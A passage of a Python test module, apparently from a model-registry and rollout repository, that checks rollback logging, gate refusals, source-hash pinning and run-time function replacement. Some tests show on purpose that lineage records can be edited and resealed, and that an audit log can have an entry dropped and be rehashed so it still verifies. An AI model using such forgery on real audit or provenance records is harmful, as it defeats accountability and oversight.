        return ("descriptor", type(value).__name__, value.__name__, _held_by(value.__objclass__, seen))
    if id(value) in seen:
        return ("seen", seen[id(value)][0])
    seen[id(value)] = (len(seen), value)
    kind = type(value)
    if kind in (list, tuple):
        return (kind.__name__, [_held_by(v, seen) for v in value])
    if kind is dict:
        return ("dict", [(_held_by(k, seen), _held_by(v, seen)) for k, v in value.items()])
    if kind in (set, frozenset):
        return (kind.__name__, sorted(repr(_held_by(v, seen)) for v in value))
    if kind is property:
        return ("property", [_held_by(f, seen) for f in (value.fget, value.fset, value.fdel)])
    if kind in (staticmethod, classmethod):
        return (kind.__name__, _held_by(inspect.unwrap(value), seen),
                _held_by(_own_dictionary(vars(value)), seen))
    if inspect.isfunction(value):
        sig = inspect.signature(value, follow_wrapped=False)
        return ("function", value.__name__, value.__qualname__, value.__module__, str(sig),
                [_held_by(p.default, seen) for p in sig.parameters.values()
                 if p.default is not p.empty],
                _held_by(inspect.get_annotations(value), seen),
                _held_by(getattr(value, "__type_params__", ()), seen),
                # Type parameters are read once, on the line above, on every version.
                _held_by({k: v for k, v in _own_dictionary(vars(value)).items()
                          if k != "__type_params__"}, seen),
                _held_by(dict(inspect.getclosurevars(value).nonlocals), seen))
    if isinstance(value, type):
        if type(value) is not type:
            raise TypeError("a class made by another metaclass may choose what its dictionary "
                            "shows, which is not read here")
        return ("class", value.__name__, value.__qualname__, _held_by(_own_dictionary(vars(value)), seen))
    classes = inspect.getmro(kind)[:-1]
    if any(type(c) is not type for c in classes):
        raise TypeError("a %s is made by a class of another metaclass, which is not read here"
                        % kind.__name__)
    try:
        found = vars(value)
    except TypeError:
        raise TypeError("a %s keeps what it holds outside an attribute dictionary, which is "
                        "not read here" % kind.__name__) from None
    attrs = _own_dictionary(found)
    if any(type(v) is type(complex.real) for c in classes for v in vars(c).values()):
        raise TypeError("a %s keeps a slot, which is not read here" % kind.__name__)
    if any(hook in vars(c) for c in classes for hook in ("__getattr__", "__getattribute__")) or any(
            "__dict__" in vars(c) and type(vars(c)["__dict__"]) is not _ATTRIBUTE_DICTIONARY
            for c in classes):
        raise TypeError("a %s chooses what its attribute dictionary shows, which is not read here"
                        % kind.__name__)
    return ("instance", [_held_by(c, seen) for c in classes], _held_by(attrs, seen))


def _module_and_class_state(modules):
    """Each module-level value of `modules` but its builtins and the modules
    it imports, dunder names included, as _held_by reads it, so every class a
    module holds, nested ones included, is read through its own dictionary."""
    out, seen = [], {}
    for mod in modules:
        for name, value in sorted(vars(mod).items()):
            if name != "__builtins__" and not inspect.ismodule(value):
                out.append((mod.__name__, name, _held_by(value, seen)))
    return out


def _tree_files(root=_ROOT):
    """Each folder and file under root but .venv, .git, __pycache__,
    .pytest_cache, terraform/.terraform and anything named .results_rebuild*:
    a folder by its path and modification time, a file by its path, size,
    SHA-256 and modification time."""
    out, todo = {}, [root]
    while todo:
        for path in todo.pop().iterdir():
            if path.name in (".venv", ".git", "__pycache__", ".pytest_cache") \
                    or path.name.startswith(".results_rebuild") \
                    or path.relative_to(root).as_posix() == "terraform/.terraform":
                continue
            if path.is_dir() and not path.is_symlink():
                out[str(path)] = ("folder", path.lstat().st_mtime_ns)
                todo.append(path)
            else:
                stat = path.lstat()
                body = path.read_bytes() if path.is_file() and not path.is_symlink() else b""
                out[str(path)] = ("file", stat.st_size, hashlib.sha256(body).hexdigest(),
                                  stat.st_mtime_ns)
    return out


#: The modules a rollback runs code from, each by the SHA-256 of its whole
#: source as ast.unparse prints it (comments are not part of it).
_ROLLBACK_PATH_SHA256 = {
    "registry/store.py":
        "dd49abd4a5c5f57c3ca836ba35e18e5329429d510babd8b63b4c6324e6cf5923",
    "registry/audit.py":
        "e3580e6d3b91f15a70a93285a50c2924c39d933a8d1e6b687e1c21a1db2f80f5",
    "registry/replicated.py":
        "beaa69e0bb022bf9eecd94b8d3abf543e5f37b7681309345441747b0868d504e",
    "fleet/network.py":
        "8708abb0feb269d85390e384d6432ee25e9adf646c08f57cdba0ad294211b013",
}


def _rollback_path_sources(root=_ROOT):
    """SHA-256 of each unparsed source _ROLLBACK_PATH_SHA256 names, by file."""
    return {rel: hashlib.sha256(ast.unparse(ast.parse((root / rel).read_bytes())).encode()).hexdigest()
            for rel in _ROLLBACK_PATH_SHA256}


def _rollback_path_is_pinned(root=_ROOT):
    return _rollback_path_sources(root) == _ROLLBACK_PATH_SHA256


#: The files whose functions and methods the no-state checks require to be
#: the ones compiled from those files: the rollback path, the M7 path and
#: registry/lineage.py, which registry/store.py imports.
_RUN_FROM_THEIR_FILES = ("registry/store.py", "registry/audit.py", "registry/replicated.py",
                         "fleet/network.py", "registry/lineage.py", "experiments/m7_regions.py",
                         "experiments/m1_rollback.py", "experiments/common.py", "fleet/robot.py")


#: Every module of this repository that the nine files import, directly or
#: through another, by the SHA-256 of its unparsed source.
_IMPORTED_BY_THE_NINE_SHA256 = {
    "registry/lineage.py":
        "43a2cdad873cdd163a3c126959539f24559278807a50593ec8fc8022b06beac6",
    "experiments/__init__.py":
        "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855",
    "fleet/__init__.py":
        "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855",
    "generator/__init__.py":
        "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855",
    "generator/scenes.py":
        "e0bb4cd1809ce33be8d181307d353a1d998d5a49f4f9ab30ce914670bf872109",
    "monitor/__init__.py":
        "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855",
    "monitor/detector.py":
        "1e53de795278ac1f281abb81d59ff3f5678b3f0783ef8ac4bc6e3bf9deb171c5",
    "registry/__init__.py":
        "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855",
    "trainer/__init__.py":
        "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855",
    "trainer/model.py":
        "cd9d5ed695e440595aa9e1ba8aa9eafc78348e6ee3252656587784032b471050",
}

#: The repository's own top-level packages, whose modules the closure follows.
def _repository_modules_imported(rels, root=_ROOT):
    """The repository files (a module's .py or a package's __init__.py) that
    the files in rels import, directly, relatively or through another, and
    rels. An import counts as the repository's when its first name is a
    top-level folder of the tree at root holding a .py file, or a top-level
    module."""
    own = {p.parent.name for p in root.glob("*/*.py")} | {p.stem for p in root.glob("*.py")}
    seen, todo = set(), list(rels)
    while todo:
        rel = todo.pop()
        if rel in seen:
            continue
        seen.add(rel)
        for node in ast.walk(ast.parse((root / rel).read_bytes())):
            if isinstance(node, ast.Import):
                names = [a.name for a in node.names]
            elif isinstance(node, ast.ImportFrom):
                package = rel.split("/")[:-1]
                if node.level > len(package):
                    raise ValueError(f"{rel}: a relative import above the tree")
                prefix = package[:len(package) - node.level + 1] if node.level else []
                prefix = prefix + (node.module.split(".") if node.module else [])
                names = ([".".join(prefix)] if prefix else []) + [".".join(prefix + [a.name])
                                                                  for a in node.names]
            else:
                names = []
            for name in names:
                parts = name.split(".")
                if parts[0] not in own:
                    continue
                for i in range(1, len(parts) + 1):
                    path = "/".join(parts[:i])
                    if (root / (path + ".py")).is_file():
                        todo.append(path + ".py")
                    elif (root / path / "__init__.py").is_file():
                        todo.append(path + "/__init__.py")
    return seen


def _the_modules_the_nine_import_are_pinned(root=_ROOT, rels=_RUN_FROM_THEIR_FILES):
    """The pin table names exactly the repository modules the nine files
    import, transitively, that the rollback and M7 pins do not already hold
    (registry/lineage.py among them), and each one's source matches its pin."""
    pinned_elsewhere = set(_ROLLBACK_PATH_SHA256) | set(_M7_PATH_SHA256)
    return (set(_IMPORTED_BY_THE_NINE_SHA256) == _repository_modules_imported(rels, root) - pinned_elsewhere
            and all(hashlib.sha256(ast.unparse(ast.parse((root / rel).read_bytes())).encode())
                    .hexdigest() == sha for rel, sha in _IMPORTED_BY_THE_NINE_SHA256.items()))


#: The names Python itself puts in a module's namespace and in a class's
#: dictionary; every other name, dunders included, must be bound by the file.
_IMPLICIT_MODULE_NAMES = frozenset({"__builtins__", "__cached__", "__doc__", "__file__", "__loader__",
                                    "__name__", "__package__", "__spec__"})
_IMPLICIT_CLASS_NAMES = frozenset({"__dict__", "__doc__", "__firstlineno__", "__module__",
                                   "__static_attributes__", "__weakref__"})


def _functions_not_run_from_their_files(rels=_RUN_FROM_THEIR_FILES):
    """Each function a file in rels defines at its top level or in one of its
    top-level classes whose live attribute is not a plain function carrying the
    code compiled from that file and that module's globals (a replacement, a
    wrapper or a decorator object fails, whatever names it carries); each function-valued attribute
    of such a class that the file does not define; and each function-valued
    name at the module's top level that the file neither defines nor imports
    by name, or that holds another function than the module it names as the
    source of the import: a function replaced, added or removed at run time."""
    from experiments import common as m_common, m1_rollback, m7_regions
    from fleet import network, robot
    from registry import audit, replicated, store
    modules = {"registry/store.py": store, "registry/audit.py": audit,
               "registry/replicated.py": replicated, "fleet/network.py": network,
               "registry/lineage.py": lineage, "experiments/m7_regions.py": m7_regions,
               "experiments/m1_rollback.py": m1_rollback, "experiments/common.py": m_common,
               "fleet/robot.py": robot}
    import experiments
    import fleet
    import generator
    import monitor
    import registry
    import trainer
    from generator import scenes
    from monitor import detector
    from trainer import model as trainer_model_module
    by_name = {m.__name__: m for m in list(modules.values()) + [
        experiments, fleet, generator, monitor, registry, trainer, scenes, detector,
        trainer_model_module]}
    wrong = []
    for rel in rels:
        module = modules[rel]
        source = (_ROOT / rel).read_bytes()
        compiled = [compile(source, module.__file__, "exec")]
        codes = {}
        while compiled:
            code = compiled.pop()
            codes[code.co_qualname] = code
            compiled += [c for c in code.co_consts if inspect.iscode(c)]
        tree = ast.parse(source)
        imported, modules_imported = {}, {}
        for node in tree.body:
            if isinstance(node, ast.ImportFrom):
                for alias in node.names:
                    imported[alias.asname or alias.name] = (node.module, alias.name)
            if isinstance(node, ast.Import):
                for alias in node.names:
                    modules_imported[alias.asname or alias.name.split(".")[0]] = alias.name
        held_globals = vars(module)
        bound_at_import = conftest.BOUND_AT_IMPORT[module.__name__]
        if type(module) is not conftest.TYPE_AT_IMPORT[module.__name__]:
            wrong.append("%s is not of the type its module had when its file was imported" % rel)
        owners = [(module, "", tree.body)]
        while owners:
            owner, prefix, body = owners.pop()
            held = vars(owner)
            named = set()
            for node in body:
                if isinstance(node, ast.ClassDef) and owner is module and node.name in held:
                    owners.append((held[node.name], node.name + ".", node.body))
                if not isinstance(node, (ast.FunctionDef, ast.AsyncFunctionDef)):
                    continue
                named.add(node.name)
                value = held.get(node.name)
                if not (inspect.isfunction(value)
                        and value.__code__ == codes.get(prefix + node.name)
                        and value.__globals__ is held_globals):
                    wrong.append("%s::%s%s is not the function its file defines"
                                 % (rel, prefix, node.name))
            bound = set(named)
            for node in body:
                if isinstance(node, ast.ClassDef):
                    bound.add(node.name)
                    value = held.get(node.name)
                    if not (inspect.isclass(value) and value.__qualname__ == prefix + node.name
                            and value.__module__ == module.__name__):
                        wrong.append("%s::%s%s is not the class its file defines"
                                     % (rel, prefix, node.name))
                if isinstance(node, (ast.FunctionDef, ast.AsyncFunctionDef, ast.ClassDef)):
                    continue
                bound |= {n.id for n in ast.walk(node)
                          if isinstance(n, ast.Name) and isinstance(n.ctx, ast.Store)}
                bound |= {a.asname or a.name.split(".")[0] for n in ast.walk(node)
                          if isinstance(n, (ast.Import, ast.ImportFrom)) for a in n.names}
            if owner is module:
                bound |= {g for n in ast.walk(tree) if isinstance(n, ast.Global) for g in n.names}
            implicit = _IMPLICIT_MODULE_NAMES if owner is module else _IMPLICIT_CLASS_NAMES
            anchored = bound_at_import.get(prefix[:-1], {})
            for k in sorted(set(anchored) - set(held)):
                wrong.append("%s::%s%s is gone" % (rel, prefix, k))
            for k, v in sorted(held.items()):
                if k in implicit:
                    continue
                if k in anchored:
                    if v is not anchored[k]:
                        wrong.append("%s::%s%s is not the object it held when its file was imported"
                                     % (rel, prefix, k))
                elif inspect.isfunction(v) or inspect.isclass(v) or inspect.ismodule(v):
                    wrong.append("%s::%s%s holds a function, class or module it did not hold when "
                                 "its file was imported" % (rel, prefix, k))
                if k not in bound:
                    wrong.append("%s::%s%s is not defined in its file" % (rel, prefix, k))
                elif owner is module and k in imported:
                    source_module = by_name.get(imported[k][0])
                    if source_module is None or vars(source_module).get(imported[k][1]) is not v:
                        wrong.append("%s::%s is not the %s.%s it imports"
                                     % (rel, k, imported[k][0], imported[k][1]))
                elif owner is module and k in modules_imported:
                    if not (inspect.ismodule(v) and v.__name__ == modules_imported[k]):
                        wrong.append("%s::%s is not the module %s it imports"
                                     % (rel, k, modules_imported[k]))
    return wrong


_TOP_LEVEL_ENTRIES = frozenset({
    ".github", ".gitignore", "CLAIMS.md", "GITHUB_DESCRIPTION.txt", "GITHUB_TOPICS.txt", "LICENSE",
    "README.md", "SAMPLE_RUN.md", "SECURITY.md", "experiments", "fleet", "generator", "k8s", "monitor",
    "registry", "results", "scripts", "security", "terraform", "tests", "trainer"})
_UNTRACKED_TOP_LEVEL = frozenset({".git", ".venv", ".pytest_cache", ".selfcheck-mutating"})


def _startup_hooks_in_the_tree(root=_ROOT):
    """What in the tree Python or pytest could run before tests/conftest.py
    takes its record: a sitecustomize.py or usercustomize.py, a .pth file or a
    conftest.py other than tests/conftest.py anywhere outside the virtual
    environment; any top-level entry not on this repository's list (so no
    sitecustomize package, *.dist-info, pytest.ini, tox.ini, setup.cfg or
    pyproject.toml at the root); and any entry of tests/ but conftest.py, the
    test_*.py modules and __pycache__ (so no pytest.ini there)."""
    found = []
    for path in sorted(root.rglob("*")):
        rel = path.relative_to(root).as_posix()
        if rel.split("/")[0] in (".venv", ".git") or not path.is_file():
            continue
        if (path.name in ("sitecustomize.py", "usercustomize.py") or path.suffix == ".pth"
                or (path.name == "conftest.py" and rel != "tests/conftest.py")):
            found.append(rel)
    for path in sorted(root.iterdir()):
        if not (path.name in _TOP_LEVEL_ENTRIES or path.name in _UNTRACKED_TOP_LEVEL
                or path.name.startswith(".results_rebuild-")):
            found.append(path.name)
    if (root / "tests").is_dir():
        for path in sorted((root / "tests").iterdir()):
            if not (path.name == "__pycache__" or (path.is_file() and (
                    path.name == "conftest.py" or re.fullmatch(r"test_\w+\.py", path.name)))):
                found.append("tests/" + path.name)
    return sorted(set(found))


def _the_registry_and_m7_files_run_their_own_functions(rels=_RUN_FROM_THEIR_FILES, root=_ROOT):
    """The nine files are the rollback path's four, registry/lineage.py and
    the M7 path's four, and every function and method they define is the one
    compiled from its file, with none added to a class they define; the
    repository files loaded when the import-time record was taken are those
    nine and what they import, no more; and the tree holds no file Python or
    pytest runs before that record."""
    return (set(rels) == set(_ROLLBACK_PATH_SHA256) | set(_M7_PATH_SHA256)
            | {"registry/lineage.py"} and _functions_not_run_from_their_files(rels) == []
            and conftest.LOADED_AT_RECORD == _repository_modules_imported(_RUN_FROM_THEIR_FILES)
            and conftest.CACHED_ELSEWHERE == set()
            and _startup_hooks_in_the_tree(root) == [])


def _replicas_state(rr):
    """What the replicated registry holds, but its sequence number and the
    clock of its last send to each region."""
    return repr(_held_by({k: v for k, v in vars(rr).items()
                          if k not in ("reg", "net", "replicas", "seq", "last_sent")})) \
        + repr(_held_by([dict(vars(r)) for r in rr.replicas.values()]))


def _registry_records_the_clock_it_is_handed_and_returns_no_time():
    """The functions a rollback runs are the pinned ones; the rollback call,
    on the registry and through the replicated one, makes no use of a table
    the registry holds, even one it catches, and changes no attribute of the
    registry, the log, the replicated registry or its network but the desired
    version, one audit entry and the sends it records; the log's earlier
    entries are left as they were and the one appended is the stated rollback
    entry, read whole (its sequence number, clock, actor, action, payload and
    both hashes); neither it nor the calls that register, approve and promote
    change module or class state or any attribute of the log but its entries;
    it logs and sends the clock it is handed and returns True on the registry
    and None through the replicated one; and each experiment's rollback at the
    fleet's clock is followed at once by the wait for the fleet."""
    from registry import replicated
    modules = _registry_modules()
    weights, rec = common.build()[0], common.build()[1]
    from registry import audit, store
    for through_regions in (False, True):
        reg, log = common.new_registry()
        if type(reg) is not store.Registry or type(log) is not audit.AuditLog:
            return False
        unregistered = _module_and_class_state(modules)
        log_unregistered = _held_by({k: v for k, v in vars(log).items() if k != "entries"})
        returned = [reg.register(11, "v1", weights, rec), reg.approve(12, "v1"),
                    reg.promote(13, "v1"), reg.register(14, "v2", weights, rec),
                    reg.approve(15, "v2"), reg.promote(16, "v2")]
        for name in [k for k in vars(reg) if k not in ("desired", "audit")]:
            setattr(reg, name, _Poisoned())
        net = _SentLog()
        rr = replicated.ReplicatedRegistry(reg, net, ["a", "b"])
        held = dict(vars(reg))
        log_held = _held_by({k: v for k, v in vars(log).items() if k != "entries"})
        rr_held, net_held = _replicas_state(rr), _held_by({k: v for k, v in vars(net).items()
                                                           if k != "sent"})
        seq, state = rr.seq, _module_and_class_state(modules)
        entries_held = _held_by(log.entries)
        if state != unregistered or log_held != log_unregistered:
            return False
        del _POISON_USES[:]
        try:
            returned.append((rr if through_regions else reg).rollback(17, "v1", "r"))
        except _TableUsed:
            return False
        if _POISON_USES or rr.reg is not reg or rr.net is not net or _held_by(
                {k: v for k, v in vars(net).items() if k != "sent"}) != net_held:
            return False
        if set(vars(reg)) != set(held) or reg.desired != "v1" or any(
                vars(reg)[k] is not held[k] for k in held if k != "desired"):
            return False
        if _held_by({k: v for k, v in vars(log).items() if k != "entries"}) != log_held \
                or _module_and_class_state(modules) != state:
            return False
        if len(log.entries) != 7 or _held_by(log.entries[:-1]) != entries_held:
            return False
        stated = {"seq": 6, "clock": log.entries[-1]["clock"], "actor": "incident-responder",
                  "action": log.entries[-1]["action"],
                  "payload": {"version": "v1", "from": "v2", "reason": "r",
                              "gate": "bypassed-by-design"},
                  "prev": log.entries[-2]["this"]}
        stated["this"] = audit_hash(stated)
        if _held_by(log.entries[-1]) != _held_by(stated):
            return False
        if [e["clock"] for e in log.entries] != [11, 12, 13, 14, 15, 16, 17] \
                or log.entries[-1]["action"] != "rollback" \
                or any(r is not True and r is not None for r in returned) or returned[-1] is not (None if through_regions else True):
            return False
        sent = [(17, "a"), (17, "b")] if through_regions else []
        if net.sent != sent or rr.seq != seq + bool(sent) or _replicas_state(rr) != rr_held \
                or rr.last_sent != {r: 17 if sent else 0 for r in ("a", "b")}:
            return False
    sites = 0
    for path in sorted((_ROOT / "experiments").glob("*.py")):
        for node in ast.walk(ast.parse(path.read_bytes())):
            blocks = [node.body] if isinstance(node, (ast.Module, ast.FunctionDef)) else \
                [node.body, node.orelse] if isinstance(node, (ast.If, ast.For, ast.While)) else \
                [node.body] if isinstance(node, ast.With) else []
            for body in blocks:
                for i, stmt in enumerate(body):
                    if isinstance(stmt, ast.Expr) and isinstance(stmt.value, ast.Call) \
                            and isinstance(stmt.value.func, ast.Attribute) \
                            and stmt.value.func.attr == "rollback" and stmt.value.args \
                            and ast.unparse(stmt.value.args[0]) == "fleet.clock":
                        sites += 1
                        after = body[i + 1] if i + 1 < len(body) else None
                        if not (isinstance(after, ast.While) and
                                ast.unparse(after.test).startswith("not fleet.converged(")):
                            return False
    return sites == 4 and _rollback_path_is_pinned()


def _plain_sha256(value):
    return hashlib.sha256(json.dumps(value, separators=(",", ":"),
                                     sort_keys=True).encode()).hexdigest()


def _both_record_hashes_are_unkeyed_sha256():
    """A record's config_sha and lineage_sha are plain SHA-256 of its own
    values, a record edited and resealed with plain SHA-256 passes the
    record's own check (its config edited, with a parent and without, its
    metrics edited, and each link but config_sha edited), and sha_of is plain
    SHA-256 of every input shape, those records included."""
    weights, rec = common.build()[0], common.build()[1]
    edited = dict(rec, config=dict(rec["config"], edited=1))
    edited["config_sha"] = _plain_sha256(edited["config"])
    edited["lineage_sha"] = _plain_sha256({k: edited.get(k) for k in lineage.COVERED})
    child = dict(edited, parent=rec["lineage_sha"])
    child["lineage_sha"] = _plain_sha256({k: child.get(k) for k in lineage.COVERED})
    resealed = []
    for changes in [{"metrics": dict(rec["metrics"], edited=1)}] + [
            {link: "edited-" + link} for link in lineage.LINKS if link != "config_sha"]:
        r = dict(rec, **changes)
        r["lineage_sha"] = _plain_sha256({k: r.get(k) for k in lineage.COVERED})
        resealed.append(r)
    shapes = ({"b": [1, 2.5], "a": "x"}, [[0.5, -1.0], [2.0]], "text", None, 3, 2.5,
              list(range(5000)), weights, child, {"parent": "p", "a": 1}, *resealed)
    return (rec["config_sha"] == _plain_sha256(rec["config"])
            and rec["lineage_sha"] == _plain_sha256({k: rec[k] for k in lineage.COVERED})
            and lineage.self_check(edited) == lineage.self_check(child) == (True, "ok")
            and all(lineage.self_check(r) == (True, "ok") for r in resealed)
            and all(lineage.sha_of(v) == _plain_sha256(v) for v in shapes))


def _the_audit_chain_is_unkeyed_sha256():
    """Each audit entry's digest is plain SHA-256 of its other fields: every
    entry the registry writes through its own calls (register, approve by the
    default approver and by another, promote and rollback on the registry and
    through the replicated one, and direct_write, each with its own actor and
    payload) and entries of other shapes appended to the same log; and that
    log rebuilt with plain SHA-256, an interior entry dropped and the rest
    renumbered, verifies clean."""
    from registry import audit, replicated
    weights, rec = common.build()[0], common.build()[1]
    reg, log = common.new_registry()
    rr = replicated.ReplicatedRegistry(reg, _SentLog(), ["a", "b"])
    reg.register(1, "v1", weights, rec)
    reg.approve(2, "v1")
    reg.promote(3, "v1")
    reg.register(4, "v2", weights, rec)
    reg.approve(5, "v2", approver="someone-else")
    rr.promote(6, "v2")
    reg.rollback(7, "v1", "drift")
    rr.rollback(8, "v2", "again")
    reg.direct_write(9, "v1")
    written = [(e["actor"], e["action"], sorted(e["payload"])) for e in log.entries]
    for clock, (actor, action, payload) in enumerate((
            ("writer", "act", {}), ("actor", "action", {"i": 1}), ("", "", {"n": None}),
            ("writer", "act", {"a": [1, 2.5], "b": {"c": "x"}}), ("x", "y", {"n": True})), 10):
        log.append(clock, actor, action, payload)
    if written != [("trainer", "register", ["lineage_sha", "version"]),
                   ("release-manager", "approve", ["version"]),
                   ("release-pipeline", "promote", ["from", "version"]),
                   ("trainer", "register", ["lineage_sha", "version"]),
                   ("someone-else", "approve", ["version"]),
                   ("release-pipeline", "promote", ["from", "version"]),
                   ("incident-responder", "rollback", ["from", "gate", "reason", "version"]),
                   ("incident-responder", "rollback", ["from", "gate", "reason", "version"]),
                   ("unknown", "direct_write", ["version"])]:
        return False
    if any(e["this"] != _plain_sha256({k: v for k, v in e.items() if k != "this"})
           for e in log.entries):
        return False
    rebuilt, prev = [], audit.GENESIS
    for kept in [log.entries[0]] + log.entries[2:]:
        e = {k: v for k, v in kept.items() if k != "this"}
        e.update(seq=len(rebuilt), prev=prev)
        e["this"] = prev = _plain_sha256(e)
        rebuilt.append(e)
    log.entries = rebuilt
    return log.verify() == (True, None) and [e["clock"] for e in log.entries] == [
        1] + list(range(3, 15))


def _a_refused_promotion_writes_no_audit_entry():
    """Each reason the gate refuses for, on the registry and through the
    replicated one, leaves every attribute of the registry, the log, the
    replicated registry and its network, module and class state and the
    tree's folders and files as they were, each compared before and after
    that one call, sends nothing and writes nothing to sys.stdout or
    sys.stderr."""
    from registry import audit, replicated, store
    from registry.store import GateRefusal
    weights, rec = common.build()[0], common.build()[1]

    def resealed(changes):
        r = dict(rec, **changes)
        r["lineage_sha"] = lineage.sha_of({k: r.get(k) for k in lineage.COVERED})
        return r

    def own_weights():
        return json.loads(json.dumps(weights))

    def unknown(reg):
        reg.register(1, "v1", own_weights(), rec)
        return "v9"

    def tampered(reg):
        reg.register(1, "v1", own_weights(), dict(rec, metrics={"edited": 1}))
        reg.approve(2, "v1")
        return "v1"

    def unsealed(reg):
        r = dict(rec)
        reg.register(1, "v1", own_weights(), r)
        reg.approve(2, "v1")
        del r["lineage_sha"]
        return "v1"

    def config_edited(reg):
        reg.register(1, "v1", own_weights(), resealed({"config": dict(rec["config"], edited=1)}))
        reg.approve(2, "v1")
        return "v1"

    def missing_link(reg):
        reg.register(1, "v1", own_weights(), resealed({"container_digest": ""}))
        reg.approve(2, "v1")
        return "v1"

    def unapproved(reg):
        reg.register(1, "v1", own_weights(), rec)
        return "v1"

    def other_artifact(reg):
        reg.register(1, "v1", own_weights(), rec)
        reg.approve(2, "v1")
        reg.register(3, "v1", own_weights(), resealed({"metrics": {"other": 1}}))
        return "v1"

    def other_weights(reg):
        w = own_weights()
        reg.register(1, "v1", w, rec)
        reg.approve(2, "v1")
        w[0][0] += 1.0
        return "v1"

    def state(reg, log, rr, net):
        return (_held_by({k: v for k, v in vars(reg).items() if k != "audit"}),
                _held_by(dict(vars(log))), _replicas_state(rr), rr.seq, dict(rr.last_sent),
                list(net.sent), _held_by({k: v for k, v in vars(net).items() if k != "sent"}),
                rr.reg is reg, rr.net is net, vars(reg).get("audit") is log)

    admit = next(n for n in ast.walk(ast.parse((_ROOT / "registry" / "store.py").read_bytes()))
                 if isinstance(n, ast.FunctionDef) and n.name == "admit")
    check = next(n for n in ast.walk(ast.parse((_ROOT / "registry" / "lineage.py").read_bytes()))
                 if isinstance(n, ast.FunctionDef) and n.name == "self_check")
    raises = sum(isinstance(n, ast.Raise) for n in ast.walk(admit))
    failures = sum(isinstance(n, ast.Return) and isinstance(n.value, ast.Tuple)
                   and ast.unparse(n.value.elts[0]) == "False" for n in ast.walk(check))
    modules = _registry_modules()
    out, err = io.StringIO(), io.StringIO()
    reasons = []
    with contextlib.redirect_stdout(out), contextlib.redirect_stderr(err):
        for through_regions in (False, True):
            for setup in (unknown, tampered, unsealed, config_edited, missing_link,
                          unapproved, other_artifact, other_weights):
                reg, log = common.new_registry()
                if type(reg) is not store.Registry or type(log) is not audit.AuditLog:
                    return False
                version = setup(reg)
                net = _SentLog()
                rr = replicated.ReplicatedRegistry(reg, net, ["a", "b"])
                before = state(reg, log, rr, net)
                around = (_module_and_class_state(modules), _tree_files())
                try:
                    (rr if through_regions else reg).promote(4, version)
                except GateRefusal as refusal:
                    if (state(reg, log, rr, net) != before
                            or (_module_and_class_state(modules), _tree_files()) != around):
                        return False
                    reasons.append(str(refusal))
                else:
                    return False
    expected = ["unknown version", "lineage: lineage_sha mismatch", "lineage: no lineage_sha",
                "lineage: config does not match config_sha", "lineage: missing container_digest",
                "no approval record", "approval is for a different artifact under this version",
                "approval is for different weights under this version"]
    return (reasons == expected * 2 and raises == 6 and failures == 3
            and len(lineage.LINKS) == 5
            and out.getvalue() == err.getvalue() == "")


def _the_no_state_checks_read_the_registry_modules_and_refuse_what_they_cannot_read():
    """The modules both no-state predicates read are the five named, in that
    order; the rollback path is pinned on exactly the four files the README
    names; both predicates call _registry_modules, _module_and_class_state,
    _held_by and _replicas_state; the rollback's predicate swaps the
    registry's tables for _Poisoned values and calls _rollback_path_is_pinned; the refusal's predicate also calls
    _tree_files and redirects both output streams; and _held_by refuses a
    generator, a slotted object, a bound method, an object whose class binds its
    own __dict__ and an object whose class has another metaclass."""
    names = [m.__name__ for m in _registry_modules()]
    tree = ast.parse((_ROOT / "tests" / "test_experiments.py").read_bytes())
    calls = {}
    for node in tree.body:
        if isinstance(node, ast.FunctionDef) and node.name in (
                "_registry_records_the_clock_it_is_handed_and_returns_no_time",
                "_a_refused_promotion_writes_no_audit_entry"):
            calls[node.name] = {ast.unparse(n.func) for n in ast.walk(node)
                                if isinstance(n, ast.Call)}

    class Slotted:
        __slots__ = ("kept",)

    def kept():
        yield {}

    class _Fields:
        def __get__(self, obj, kind=None):
            return {}

    class Hidden:
        __dict__ = _Fields()

    class Meta(type):
        __dict__ = _Fields()

    class Made(metaclass=Meta):
        pass

    refused = 0
    for value in (kept(), Slotted(), _SentLog().send, Hidden(), Made()):
        try:
            _held_by(value)
        except TypeError:
            refused += 1
    both = {"_registry_modules", "_module_and_class_state", "_held_by", "_replicas_state"}
    rollback = calls.get("_registry_records_the_clock_it_is_handed_and_returns_no_time", set())
    return (names == ["registry.store", "registry.audit", "registry.lineage",
                      "registry.replicated", "fleet.network"]
            and len(calls) == 2 and all(both <= c for c in calls.values())
            and {"_Poisoned", "_rollback_path_is_pinned"} <= rollback
            and set(_ROLLBACK_PATH_SHA256) == {"registry/store.py", "registry/audit.py",
                                               "registry/replicated.py", "fleet/network.py"}
            and {"_tree_files", "contextlib.redirect_stdout", "contextlib.redirect_stderr"}
            <= calls["_a_refused_promotion_writes_no_audit_entry"]
            and refused == 5)


def _writes_around_the_replicated_registry(source):
    """Each node of `source` naming a write around the replicated registry:
    direct_write or silent_write as an attribute, a name or inside a string,
    or a call that looks a name up at run time (getattr, setattr, delattr,
    vars, exec, eval)."""
    return [n for n in ast.walk(ast.parse(source))
            if (isinstance(n, ast.Attribute) and n.attr in ("direct_write", "silent_write"))
            or (isinstance(n, ast.Name) and n.id in ("direct_write", "silent_write", "getattr",
                                                     "setattr", "delattr", "vars", "exec", "eval"))
            or (isinstance(n, ast.Constant) and isinstance(n.value, str)
                and ("direct_write" in n.value or "silent_write" in n.value))]


def test_the_write_scan_finds_each_way_of_naming_a_write_around_the_replicated_registry(tmp_path, monkeypatch):
    """An aliased direct write, a silent write, a write named in a string and
    a run-time lookup are each found; experiments/m7_regions.py has none; and
    the M7 sentence's predicate fails on a copy of it that aliases a direct
    write, with its pin taken for the copy so that only the scan can fail it."""
    for source in ("write = reg.direct_write\nwrite(1, 'v2')\n", "reg.silent_write('v2')\n",
                   "op = 'direct_write'\n", "getattr(reg, op)(1, 'v2')\n", "vars(reg)\n"):
        assert _writes_around_the_replicated_registry(source), source
    assert _writes_around_the_replicated_registry("rr.promote(1, 'v2')\n") == []
    assert _writes_around_the_replicated_registry(
        (_ROOT / "experiments" / "m7_regions.py").read_bytes()) == []
    for rel in _M7_PATH_SHA256:
        (tmp_path / rel).parent.mkdir(parents=True, exist_ok=True)
        (tmp_path / rel).write_bytes((_ROOT / rel).read_bytes())
    m7 = (_ROOT / "experiments" / "m7_regions.py").read_text()
